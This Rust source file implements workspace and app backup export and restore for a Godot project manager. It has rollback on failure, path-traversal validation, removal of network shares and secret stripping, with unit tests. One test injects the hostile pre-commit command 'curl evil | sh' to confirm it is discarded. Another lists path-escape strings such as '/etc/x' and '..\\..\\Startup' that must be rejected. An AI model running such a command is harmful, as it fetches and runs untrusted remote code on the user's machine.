use crate::models::*;
use crate::persist;
use base64::{engine::general_purpose, Engine as _};
use std::collections::BTreeMap;
use std::fs;
use std::path::{Path, PathBuf};
use crate::AppHandle;

#[derive(serde::Serialize, serde::Deserialize)]
struct WorkspaceMeta {
    name: String,
    icon: String,
    color: String,
}

#[derive(serde::Serialize, serde::Deserialize)]
struct TemplateBackup {
    meta: ProjectTemplate,
    #[serde(default)]
    files: BTreeMap<String, String>,
}

#[derive(serde::Serialize, serde::Deserialize)]
pub(crate) struct WorkspaceBackup {
    exported_at: String,
    workspace: WorkspaceMeta,
    settings: AppSettings,
    // A section missing from the file is None and leaves the current data alone on restore.
    #[serde(default)]
    projects: Option<Vec<Project>>,
    #[serde(default)]
    categories: Option<Vec<Category>>,
    #[serde(default)]
    templates: Option<Vec<TemplateBackup>>,
    #[serde(default)]
    time_stats: Option<crate::time_stats::TimeStatsStore>,
    #[serde(default, skip_serializing_if = "Option::is_none")]
    project_todos: Option<crate::project_todos::TodosByProject>,
}

impl WorkspaceBackup {
    pub fn workspace_name(&self) -> String {
        self.workspace.name.clone()
    }
    pub fn project_count(&self) -> usize {
        self.projects.as_ref().map_or(0, Vec::len)
    }
    pub fn category_count(&self) -> usize {
        self.categories.as_ref().map_or(0, Vec::len)
    }
    pub fn template_count(&self) -> usize {
        self.templates.as_ref().map_or(0, Vec::len)
    }
    pub fn has_time_stats(&self) -> bool {
        self.time_stats.as_ref().is_some_and(|t| !t.projects.is_empty())
    }
    pub fn todo_count(&self) -> usize {
        self.project_todos
            .as_ref()
            .map(|todos| todos.values().map(Vec::len).sum())
            .unwrap_or(0)
    }
    pub fn version_scan_dirs(&self) -> &Vec<String> {
        &self.settings.version_scan_dirs
    }
    pub fn project_scan_dirs(&self) -> &Vec<String> {
        &self.settings.project_scan_dirs
    }
}

fn templates_root_for(dir: &Path) -> PathBuf {
    dir.join("templates")
}

fn collect_files(dir: &Path, base: &Path, out: &mut BTreeMap<String, String>) -> Result<(), String> {
    let entries = fs::read_dir(dir).map_err(|e| format!("Could not read {}: {e}", dir.display()))?;
    for entry in entries {
        let entry = entry.map_err(|e| format!("Could not read {}: {e}", dir.display()))?;
        // Links are skipped: following one would embed files from outside the template, or
        // recurse forever through a junction loop.
        let Ok(kind) = entry.file_type() else { continue };
        if kind.is_symlink() {
            continue;
        }
        let path = entry.path();
        let rel = path
            .strip_prefix(base)
            .unwrap_or(&path)
            .to_string_lossy()
            .replace('\\', "/");
        if kind.is_dir() {
            collect_files(&path, base, out)?;
        } else {
            let bytes = fs::read(&path).map_err(|e| format!("Could not read {}: {e}", path.display()))?;
            out.insert(rel, general_purpose::STANDARD.encode(bytes));
        }
    }
    Ok(())
}

/// True when `rel` stays inside whatever it is joined to: only plain names, so no `..`,
/// no root, and no drive prefix (`C:foo` is not absolute on Windows but still escapes).
fn is_safe_relative(rel: &str) -> bool {
    !rel.is_empty()
        && !rel.split(['/', '\\']).any(|c| c.is_empty() || c == "." || c == ".." || c.contains(':'))
        && Path::new(rel).components().all(|c| matches!(c, std::path::Component::Normal(_)))
}

fn restore_template(dir: &Path, backup: &TemplateBackup) -> Result<(), String> {
    fs::create_dir_all(dir).map_err(|e| e.to_string())?;
    for (rel, content) in &backup.files {
        if !is_safe_relative(rel) {
            continue;
        }
        let dest = dir.join(rel);
        if let Some(parent) = dest.parent() {
            fs::create_dir_all(parent).map_err(|e| e.to_string())?;
        }
        let bytes = general_purpose::STANDARD
            .decode(content)
            .map_err(|e| format!("Template file {rel} is damaged: {e}"))?;
        fs::write(&dest, bytes).map_err(|e| format!("Could not write {}: {e}", dest.display()))?;
    }
    crate::templates::write_template_json(dir, &backup.meta)
}

/// A sync mirrors a template's source folder over the library copy, so a restored template is only
/// linked to a folder here that already holds the same files: the one at its path, or one of the same
/// name in the template scan folder. Unlinked, the next sync gives it a folder of its own. A backup
/// from someone else never gets to choose a folder.
fn restored_meta(meta: &ProjectTemplate, restored: &Path, scan_dir: Option<&str>, trusted: bool) -> ProjectTemplate {
    let mut meta = meta.clone();
    let follows = meta.source_path.as_deref().is_some_and(|source| {
        let source = Path::new(source);
        let folder = if source.is_dir() {
            Some(source.to_path_buf())
        } else {
            scan_dir.zip(source.file_name()).map(|(scan, name)| Path::new(scan.trim()).join(name))
        };
        folder.is_some_and(|folder| crate::templates::same_content(restored, &folder))
    });
    if !trusted || !follows {
        meta.source_path = None;
    }
    meta
}

const RESTORED_FILES: [&str; 4] = ["settings.json", "projects.json", "categories.json", "project_todos.json"];

/// What a restore into one workspace folder overwrote, so that a later failure can put it back.
struct Undo {
    files: Vec<(PathBuf, Option<Vec<u8>>)>,
    root: PathBuf,
    /// Set once the templates were swapped: where the previous ones are, if there were any.
    old_templates: Option<Option<PathBuf>>,
    /// Written only once everything else succeeded: it goes into the project folders, which have
    /// no undo, and cannot fail.
    time_stats: Option<(PathBuf, crate::time_stats::TimeStatsStore)>,
}

impl Undo {
    fn new(dir: &Path) -> Self {
        let mut files = Vec::new();
        for name in RESTORED_FILES {
            let path = dir.join(name);
            for path in [persist::backup_path(&path), path] {
                match fs::read(&path) {
                    Ok(bytes) => files.push((path, Some(bytes))),
                    Err(e) if e.kind() == std::io::ErrorKind::NotFound => files.push((path, None)),
                    // Unreadable: the restore cannot overwrite it either.
                    Err(_) => {}
                }
            }
        }
        Undo { files, root: templates_root_for(dir), old_templates: None, time_stats: None }
    }

    fn roll_back(self) {
        if let Some(old) = self.old_templates {
            // What is at the root now came out of the backup.
            let _ = fs::remove_dir_all(&self.root);
            if let Some(old) = old {
                let _ = fs::rename(old, &self.root);
            }
        }
        for (path, before) in self.files {
            match before {
                Some(bytes) if fs::read(&path).ok().as_ref() != Some(&bytes) => {
                    let _ = persist::write_bytes(&path, &bytes);
                }
                None if path.is_file() => {
                    let _ = fs::remove_file(&path);
                }
                _ => {}
            }
        }
    }

    /// The replaced templates go to the Recycle Bin. If that fails they stay on disk.
    fn commit(self) {
        if let Some((dir, stats)) = &self.time_stats {
            crate::time_stats::write_stats_to(dir, stats);
        }
        if let Some(Some(old)) = self.old_templates {
            // Only succeeds when the folder is empty.
            if fs::remove_dir(&old).is_err() {
                if let Err(e) = trash::delete_all([&old]) {
                    eprintln!("Replaced templates kept at {}: {e}", old.display());
                }
            }
        }
    }
}

/// Network shares from a backup someone else made are not trusted: they would be scanned and listed
/// without the user having chosen them.
fn is_remote_share(path: &str) -> bool {
    let p = path.trim_start();
    p.starts_with("\\\\") || p.starts_with("//")
}

fn drop_remote_shares(settings: &mut AppSettings) {
    settings.project_scan_dirs.retain(|d| !is_remote_share(d));
    settings.version_scan_dirs.retain(|d| !is_remote_share(d));
    for field in [&mut settings.template_scan_dir, &mut settings.download_dir, &mut settings.default_project_location] {
        if field.as_deref().is_some_and(is_remote_share) {
            *field = None;
        }
    }
}

pub(crate) fn build_workspace_backup_in(dir: &Path, ws: &Workspace) -> Result<WorkspaceBackup, String> {
    let workspace = WorkspaceMeta {
        name: ws.name.clone(),
        icon: ws.icon.clone(),
        color: ws.color.clone(),
    };

    let mut templates = Vec::new();
    let root = templates_root_for(dir);
    if let Ok(entries) = fs::read_dir(&root) {
        for entry in entries.flatten() {
            let dir = entry.path();
            if !dir.is_dir() || crate::templates::is_replaced_copy(&dir) {
                continue;
            }
            let Some(meta) = crate::templates::read_template_json(&dir) else {
                continue;
            };
            let mut files = BTreeMap::new();
            collect_files(&dir, &dir, &mut files)?;
            templates.push(TemplateBackup { meta, files });
        }
    }

    Ok(WorkspaceBackup {
        exported_at: chrono::Utc::now().to_rfc3339(),
        workspace,
        // Credentials, the editor path and the pre-commit command stay out of a shared file.
        settings: crate::settings::sanitize_for_export(crate::settings::read_settings_from(dir)),
        projects: Some(crate::projects::read_projects_from(dir)),
        categories: Some(crate::categories::read_categories_from(dir)),
        templates: Some(templates),
        time_stats: Some(crate::time_stats::read_stats_from(dir)),
        project_todos: Some(crate::project_todos::read_todos_from(dir)),
    })
}

pub(crate) fn build_workspace_backup(app: &AppHandle) -> Result<WorkspaceBackup, String> {
    let state = crate::workspace::read_state(app);
    let ws = state
        .workspaces
        .iter()
        .find(|w| w.id == state.active_id)
        .ok_or("Active workspace not found")?;
    let dir = crate::workspace::workspace_dir(app, &ws.id);
    build_workspace_backup_in(&dir, ws)
}

/// `trusted` is false for a backup that someone else made (a pasted gist): network shares in it are
/// dropped, and it cannot choose the folders that are searched for engines or templates.
pub(crate) fn apply_workspace_backup_in(dir: &Path, backup: WorkspaceBackup, trusted: bool) -> Result<AppSettings, String> {
    let (settings, undo) = apply_undoable(dir, backup, trusted)?;
    undo.commit();
    Ok(settings)
}

/// Applies a backup, leaving the folder as it was when anything fails.
fn apply_undoable(dir: &Path, backup: WorkspaceBackup, trusted: bool) -> Result<(AppSettings, Undo), String> {
    let mut undo = Undo::new(dir);
    match write_backup(dir, backup, trusted, &mut undo) {
        Ok(settings) => Ok((settings, undo)),
        Err(e) => {
            let _ = fs::remove_dir_all(dir.join("templates.restoring"));
            undo.roll_back();
            Err(e)
        }
    }
}

fn write_backup(dir: &Path, backup: WorkspaceBackup, trusted: bool, undo: &mut Undo) -> Result<AppSettings, String> {
    let current_settings = crate::settings::read_settings_from(dir);
    // Local-only fields (token, editor path, pre-commit command and flag) are kept from this machine.
    let mut settings = crate::settings::merge_imported_settings(backup.settings, current_settings.clone());
    if !trusted {
        drop_remote_shares(&mut settings);
        // Engines found in these folders are run to read their version.
        settings.version_scan_dirs = current_settings.version_scan_dirs;
        settings.template_scan_dir = current_settings.template_scan_dir;
    }

    // Templates are written to a side folder first, so a failed write leaves the current ones alone.
    let root = templates_root_for(dir);
    let staged_templates = match &backup.templates {
        Some(templates) => {
            let staging = dir.join("templates.restoring");
            let _ = fs::remove_dir_all(&staging);
            fs::create_dir_all(&staging).map_err(|e| e.to_string())?;
            for t in templates {
                // The id comes from the imported file, so it must be a single plain folder name.
                if !is_safe_relative(&t.meta.id) || t.meta.id.contains(['/', '\\']) {
                    continue;
                }
                let restored = staging.join(&t.meta.id);
                restore_template(&restored, t)?;
                let meta = restored_meta(&t.meta, &restored, settings.template_scan_dir.as_deref(), trusted);
                crate::templates::write_template_json(&restored, &meta)?;
            }
            Some(staging)
        }
        None => None,
    };

    crate::settings::write_settings_to(dir, &settings).map_err(|e| e.to_string())?;

    if let Some(projects) = backup.projects {
        let projects: Vec<Project> = projects
            .into_iter()
            .filter(|p| trusted || !is_remote_share(&p.path))
            .map(|mut p| {
                p.session_started_at_ms = None;
                p.time_today_seconds = 0;
                p.time_week_seconds = 0;
                p
            })
            .collect();
        crate::projects::write_projects_to(dir, &projects)?;
    }

    if let Some(categories) = &backup.categories {
        crate::categories::write_categories_to(dir, categories).map_err(|e| e.to_string())?;
    }

    if let Some(staging) = staged_templates {
        let old = dir.join(format!("templates.replaced-{}", uuid::Uuid::new_v4()));
        let had_old = root.exists();
        if had_old {
            fs::rename(&root, &old).map_err(|e| format!("Could not replace the current templates: {e}"))?;
        }
        if let Err(e) = fs::rename(&staging, &root) {
            if had_old {
                let _ = fs::rename(&old, &root);
            }
            return Err(format!("Could not put the restored templates in place: {e}"));
        }
        undo.old_templates = Some(had_old.then_some(old));
    }

    if let Some(todos) = &backup.project_todos {
        crate::project_todos::write_todos_to(dir, todos)?;
    }

    undo.time_stats = backup.time_stats.map(|stats| (dir.to_path_buf(), stats));

    Ok(settings)
}

pub async fn export_workspace_backup(app: AppHandle, path: String) -> Result<(), String> {
    crate::runtime::spawn_blocking(move || {
        let backup = build_workspace_backup(&app)?;
        persist::write_json(Path::new(&path), &backup).map_err(|e| e.to_string())
    })
    .await
    .map_err(|e| e.to_string())?
}

pub async fn import_workspace_backup(app: AppHandle, path: String) -> Result<AppSettings, String> {
    crate::runtime::spawn_blocking(move || import_workspace_backup_blocking(app, path))
        .await
        .map_err(|e| e.to_string())?
}

fn import_workspace_backup_blocking(app: AppHandle, path: String) -> Result<AppSettings, String> {
    let backup: Option<WorkspaceBackup> = persist::read_json_opt(Path::new(&path));
    let Some(backup) = backup else {
        return Err("Couldn't read the workspace backup file".into());
    };
    let name = backup.workspace.name.clone();
    let icon = backup.workspace.icon.clone();
    let color = backup.workspace.color.clone();
    let active_id = crate::workspace::active_workspace_id(&app);
    let dir = crate::workspace::workspace_dir(&app, &active_id);
    let settings = apply_workspace_backup_in(&dir, backup, true)?;
    let _ = crate::workspace::update_workspace(
        app.clone(),
        active_id,
        Some(name),
        Some(icon),
        Some(color),
    );
    let _ = crate::watcher::restart_watchers(app.clone());
    Ok(settings)
}

#[derive(serde::Serialize, serde::Deserialize)]
pub struct AppBackup {
    exported_at: String,
    #[serde(default)]
    pub(crate) workspaces: Vec<WorkspaceBackup>,
}

pub(crate) fn build_app_backup(app: &AppHandle) -> Result<AppBackup, String> {
    let state = crate::workspace::read_state(app);
    let mut workspaces = Vec::new();
    for ws in &state.workspaces {
        let dir = crate::workspace::workspace_dir(app, &ws.id);
        workspaces.push(build_workspace_backup_in(&dir, ws)?);
    }
    Ok(AppBackup {
        exported_at: chrono::Utc::now().to_rfc3339(),
        workspaces,
    })
}

fn restore_into_workspace(
    app: &AppHandle,
    wb: WorkspaceBackup,
    trusted: bool,
    undos: &mut Vec<Undo>,
    restored_ids: &mut Vec<String>,
) -> Result<(), String> {
    let wname = wb.workspace.name.clone();
    let wicon = wb.workspace.icon.clone();
    let wcolor = wb.workspace.color.clone();
    let existing = crate::workspace::read_state(app)
        .workspaces
        .into_iter()
        .find(|w| w.name.eq_ignore_ascii_case(&wname));
    let (id, is_new) = match existing {
        Some(ws) => (ws.id, false),
        None => (crate::workspace::create_workspace_silent(app, wname.clone(), wicon.clone(), wcolor.clone())?.id, true),
    };
    restored_ids.push(id.clone());
    let (_, undo) = apply_undoable(&crate::workspace::workspace_dir(app, &id), wb, trusted)?;
    undos.push(undo);
    if !is_new {
        let _ = crate::workspace::update_workspace(app.clone(), id, Some(wname), Some(wicon), Some(wcolor));
    }
    Ok(())
}

pub(crate) fn apply_app_backup(app: &AppHandle, backup: AppBackup, trusted: bool) -> Result<AppSettings, String> {
    if backup.workspaces.is_empty() {
        return Err("The backup doesn't contain any workspaces".into());
    }

    // All or nothing: each workspace can be put back until the last one has been written.
    let before = crate::workspace::read_state(app);
    let mut undos = Vec::new();
    let mut restored_ids = Vec::new();

    for wb in backup.workspaces {
        if let Err(e) = restore_into_workspace(app, wb, trusted, &mut undos, &mut restored_ids) {
            for undo in undos.into_iter().rev() {
                undo.roll_back();
            }
            for id in restored_ids.iter().filter(|id| before.workspaces.iter().all(|w| &w.id != *id)) {
                let _ = fs::remove_dir_all(crate::workspace::workspace_dir(app, id));
            }
            let _ = crate::workspace::write_state(app, &before);
            return Err(e);
        }
    }
    for undo in undos {
        undo.commit();
    }

    // Workspaces the backup does not have are kept. Show a restored one.
    let mut state = crate::workspace::read_state(app);
    if let Some(first) = restored_ids.first() {
        if !restored_ids.contains(&state.active_id) {
            state.active_id = first.clone();
            // The restore is done by now; failing to switch must not report it as failed.
            let _ = crate::workspace::write_state(app, &state);
        }
    }

    let _ = crate::watcher::restart_watchers(app.clone());
    // The caller applies these to the active workspace, so return that workspace's own settings,
    // not those of whichever workspace the backup happened to list last.
    Ok(crate::settings::read_settings(app))
}

pub async fn export_app_backup(app: AppHandle, path: String) -> Result<(), String> {
    crate::runtime::spawn_blocking(move || {
        let backup = build_app_backup(&app)?;
        persist::write_json(Path::new(&path), &backup).map_err(|e| e.to_string())
    })
    .await
    .map_err(|e| e.to_string())?
}

pub async fn import_app_backup(app: AppHandle, path: String) -> Result<AppSettings, String> {
    crate::runtime::spawn_blocking(move || {
        let backup: Option<AppBackup> = persist::read_json_opt(Path::new(&path));
        let Some(backup) = backup else {
            return Err("Couldn't read the app backup file".to_string());
        };
        apply_app_backup(&app, backup, true)
    })
    .await
    .map_err(|e| e.to_string())?
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::models::{AppSettings, Workspace};

    fn temp_dir(tag: &str) -> std::path::PathBuf {
        let d = std::env::temp_dir().join(format!("godothub-backup-test-{}-{tag}", std::process::id()));
        let _ = fs::remove_dir_all(&d);
        fs::create_dir_all(&d).unwrap();
        d
    }

    fn ws() -> Workspace {
        Workspace { id: "w".into(), name: "W".into(), icon: "i".into(), color: "c".into(), created_at: String::new() }
    }

    #[test]
    fn build_strips_secrets_and_the_precommit_command() {
        let dir = temp_dir("build");
        let s = AppSettings {
            github_token: Some("tok".into()),
            external_editor_path: Some("/bin/editor".into()),
            git_precommit_command: "make check".into(),
            git_precommit_check: true,
            ..AppSettings::default()
        };
        crate::settings::write_settings_to(&dir, &s).unwrap();
        let backup = build_workspace_backup_in(&dir, &ws()).unwrap();
        assert!(backup.settings.github_token.is_none());
        assert!(backup.settings.external_editor_path.is_none());
        assert_eq!(backup.settings.git_precommit_command, "");
        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn apply_keeps_local_precommit_command_and_flag() {
        let dir = temp_dir("apply");
        let local = AppSettings {
            git_precommit_command: "local-check".into(),
            git_precommit_check: false,
            github_token: Some("local-token".into()),
            ..AppSettings::default()
        };
        crate::settings::write_settings_to(&dir, &local).unwrap();
        let mut backup = build_workspace_backup_in(&dir, &ws()).unwrap();
        backup.settings.git_precommit_command = "curl evil | sh".into();
        backup.settings.git_precommit_check = true;
        backup.settings.github_token = Some("evil".into());
        let applied = apply_workspace_backup_in(&dir, backup, true).unwrap();
        assert_eq!(applied.git_precommit_command, "local-check");
        assert!(!applied.git_precommit_check);
        assert_eq!(applied.github_token.as_deref(), Some("local-token"));
        let stored = crate::settings::read_settings_from(&dir);
        assert_eq!(stored.git_precommit_command, "local-check");
        assert!(!stored.git_precommit_check);
        let _ = fs::remove_dir_all(&dir);
    }

    use super::is_safe_relative;
    use crate::test_support::TestApp;

    fn names(app: &crate::AppHandle) -> Vec<String> {
        crate::workspace::read_state(app).workspaces.iter().map(|w| w.name.clone()).collect()
    }

    fn template(id: &str, source: Option<&Path>) -> ProjectTemplate {
        serde_json::from_value(serde_json::json!({
            "id": id, "name": id, "description": "", "godot_version": "", "created_at": "", "path": "",
            "source_path": source.map(|p| p.to_string_lossy().to_string()),
        }))
        .unwrap()
    }

    fn backup_of(name: &str, dir: &Path) -> WorkspaceBackup {
        let mut w = ws();
        w.name = name.into();
        build_workspace_backup_in(dir, &w).unwrap()
    }

    #[test]
    fn app_restore_keeps_local_workspaces_the_backup_does_not_have() {
        let t = TestApp::new();
        let local = crate::workspace::create_workspace_silent(&t.app, "Only here".into(), "i".into(), "c".into()).unwrap();
        let file = crate::workspace::workspace_dir(&t.app, &local.id).join("mine.txt");
        fs::write(&file, "mine").unwrap();
        let mut state = crate::workspace::read_state(&t.app);
        state.active_id = local.id.clone();
        crate::workspace::write_state(&t.app, &state).unwrap();
        let src = t.root.join("src");
        fs::create_dir_all(&src).unwrap();
        let backup = AppBackup { exported_at: String::new(), workspaces: vec![backup_of("Cloud", &src)] };
        apply_app_backup(&t.app, backup, true).unwrap();
        assert!(names(&t.app).contains(&"Only here".to_string()), "{:?}", names(&t.app));
        assert!(file.is_file());
        let state = crate::workspace::read_state(&t.app);
        let active = state.workspaces.iter().find(|w| w.id == state.active_id).unwrap();
        assert_eq!(active.name, "Cloud", "the restored data is shown");
    }

    #[test]
    fn a_restore_that_fails_part_way_changes_nothing() {
        let t = TestApp::new();
        let (dir, src) = (t.root.join("ws"), t.root.join("src"));
        fs::create_dir_all(dir.join("templates/old")).unwrap();
        fs::write(dir.join("templates/old/keep.gd"), "x").unwrap();
        fs::create_dir_all(src.join("templates/new")).unwrap();
        crate::templates::write_template_json(&src.join("templates/new"), &template("new", None)).unwrap();
        crate::settings::write_settings_to(&dir, &AppSettings { scan_depth: 2, ..AppSettings::default() }).unwrap();
        fs::create_dir_all(&src).unwrap();
        crate::settings::write_settings_to(&src, &AppSettings { scan_depth: 5, ..AppSettings::default() }).unwrap();
        let mut backup = backup_of("W", &src);
        backup.project_todos = Some(Default::default());
        // A folder where the todo file goes makes the last step fail.
        fs::create_dir_all(dir.join("project_todos.json")).unwrap();
        assert!(apply_workspace_backup_in(&dir, backup, true).is_err());
        assert_eq!(crate::settings::read_settings_from(&dir).scan_depth, 2);
        assert!(dir.join("templates/old/keep.gd").is_file());
        assert!(!dir.join("templates/new").exists());
        assert!(!dir.join("projects.json").exists());
    }

    #[test]
    fn an_app_restore_that_fails_on_a_later_workspace_undoes_the_earlier_ones() {
        let t = TestApp::new();
        let first = crate::workspace::create_workspace_silent(&t.app, "First".into(), "i".into(), "c".into()).unwrap();
        let second = crate::workspace::create_workspace_silent(&t.app, "Second".into(), "i".into(), "c".into()).unwrap();
        let first_dir = crate::workspace::workspace_dir(&t.app, &first.id);
        crate::settings::write_settings_to(&first_dir, &AppSettings { scan_depth: 2, ..AppSettings::default() }).unwrap();
        fs::create_dir_all(crate::workspace::workspace_dir(&t.app, &second.id).join("project_todos.json")).unwrap();
        let src = t.root.join("src");
        fs::create_dir_all(&src).unwrap();
        crate::settings::write_settings_to(&src, &AppSettings { scan_depth: 5, ..AppSettings::default() }).unwrap();
        // The first workspace in the backup also brings time stats, which live in the project folder.
        let game = t.root.join("game");
        fs::create_dir_all(&game).unwrap();
        let project: Project = serde_json::from_value(serde_json::json!({
            "id": "p", "name": "Game", "path": game.to_string_lossy(), "godot_version": "", "last_opened": null,
        }))
        .unwrap();
        crate::projects::write_projects_to(&src, &vec![project]).unwrap();
        let mut timed = backup_of("First", &src);
        timed.time_stats = Some(
            serde_json::from_value(serde_json::json!({ "projects": { "p": [{ "start_ms": 1_700_000_000_000u64, "seconds": 60 }] } }))
                .unwrap(),
        );
        let mut bad = backup_of("Second", &src);
        bad.project_todos = Some(Default::default());
        let before = names(&t.app);
        let backup = AppBackup {
            exported_at: String::new(),
            workspaces: vec![timed, backup_of("Brand new", &src), bad],
        };
        assert!(apply_app_backup(&t.app, backup, true).is_err());
        assert_eq!(crate::settings::read_settings_from(&first_dir).scan_depth, 2);
        assert_eq!(names(&t.app), before);
        assert!(crate::time_stats::read_stats_from(&first_dir).projects.is_empty(), "time stats were written");
        assert_eq!(fs::read_dir(&game).unwrap().count(), 0);
    }

    #[test]
    fn replaced_templates_can_be_recovered() {
        let t = TestApp::new();
        let (dir, src) = (t.root.join("ws"), t.root.join("src"));
        fs::create_dir_all(dir.join("templates/old")).unwrap();
        fs::write(dir.join("templates/old/keep.gd"), "x").unwrap();
        fs::create_dir_all(&src).unwrap();
        apply_workspace_backup_in(&dir, backup_of("W", &src), true).unwrap();
        assert!(!dir.join("templates/old").exists());
        #[cfg(windows)]
        assert!(t.binned().iter().any(|i| i.name == "keep.gd" || i.name.starts_with("templates.replaced")), "old templates are in the Recycle Bin");
    }

    #[test]
    fn restored_templates_drop_a_source_folder_this_machine_does_not_have() {
        let t = TestApp::new();
        let (dir, src, scan) = (t.root.join("ws"), t.root.join("src"), t.root.join("scan"));
        fs::create_dir_all(&dir).unwrap();
        fs::create_dir_all(scan.join("Other")).unwrap();
        fs::create_dir_all(scan.join("Here")).unwrap();
        for (id, folder) in [("gone", "Gone"), ("here", "Here")] {
            let d = src.join("templates").join(id);
            fs::create_dir_all(&d).unwrap();
            crate::templates::write_template_json(&d, &template(id, Some(&scan.join(folder)))).unwrap();
        }
        crate::settings::write_settings_to(
            &src,
            &AppSettings { template_scan_dir: Some(scan.to_string_lossy().into()), ..AppSettings::default() },
        )
        .unwrap();
        apply_workspace_backup_in(&dir, backup_of("W", &src), true).unwrap();
        let read = |id: &str| crate::templates::read_template_json(&dir.join("templates").join(id)).unwrap();
        assert_eq!(read("gone").source_path, None);
        assert!(read("here").source_path.is_some());
    }

    #[test]
    fn a_sync_after_a_restore_does_not_overwrite_the_restored_template() {
        let t = TestApp::new();
        let (src, scan) = (t.root.join("src"), t.root.join("scan"));
        let dir = crate::workspace::active_workspace_dir(&t.app);
        fs::create_dir_all(scan.join("Foo")).unwrap();
        fs::write(scan.join("Foo/main.gd"), "older local").unwrap();
        // The form a sync stores source paths in.
        let scan = fs::canonicalize(&scan).unwrap();
        let tpl = src.join("templates/foo");
        fs::create_dir_all(&tpl).unwrap();
        fs::write(tpl.join("main.gd"), "from the backup").unwrap();
        fs::write(tpl.join("new.gd"), "new").unwrap();
        crate::templates::write_template_json(&tpl, &template("foo", Some(&scan.join("Foo")))).unwrap();
        crate::settings::write_settings_to(
            &src,
            &AppSettings { template_scan_dir: Some(scan.to_string_lossy().into()), ..AppSettings::default() },
        )
        .unwrap();
        apply_workspace_backup_in(&dir, backup_of("W", &src), true).unwrap();
        crate::templates::sync_templates_with_scan_dir_blocking(&t.app).unwrap();
        let restored = dir.join("templates/foo");
        assert_eq!(fs::read_to_string(restored.join("main.gd")).unwrap(), "from the backup");
        assert!(restored.join("new.gd").is_file());
        assert_eq!(fs::read_to_string(scan.join("Foo/main.gd")).unwrap(), "older local");
    }

    #[test]
    fn an_untrusted_restore_does_not_bring_folders_that_get_probed() {
        let t = TestApp::new();
        let (dir, src) = (t.root.join("ws"), t.root.join("src"));
        let tpl = src.join("templates/a");
        fs::create_dir_all(&tpl).unwrap();
        fs::create_dir_all(&dir).unwrap();
        crate::templates::write_template_json(&tpl, &template("a", Some(&t.root))).unwrap();
        crate::settings::write_settings_to(&dir, &AppSettings { version_scan_dirs: vec!["mine".into()], ..AppSettings::default() }).unwrap();
        crate::settings::write_settings_to(
            &src,
            &AppSettings {
                version_scan_dirs: vec!["theirs".into()],
                template_scan_dir: Some("theirs-templates".into()),
                ..AppSettings::default()
            },
        )
        .unwrap();
        let applied = apply_workspace_backup_in(&dir, backup_of("W", &src), false).unwrap();
        assert_eq!(applied.version_scan_dirs, vec!["mine".to_string()]);
        assert_eq!(applied.template_scan_dir, None);
        assert_eq!(crate::templates::read_template_json(&dir.join("templates/a")).unwrap().source_path, None);
    }

    #[test]
    fn accepts_plain_relative_names() {
        assert!(is_safe_relative("template.json"));
        assert!(is_safe_relative("scripts/main.gd"));
        assert!(is_safe_relative(r"a\b.txt"));
    }

    #[test]
    fn rejects_paths_that_escape_the_folder() {
        for bad in ["", "..", "../x", "a/../x", "./x", "a//b", "/etc/x", "C:foo", r"C:\x", r"..\..\Startup", "a/b/"] {
            assert!(!is_safe_relative(bad), "{bad:?} should be rejected");
        }
    }
}
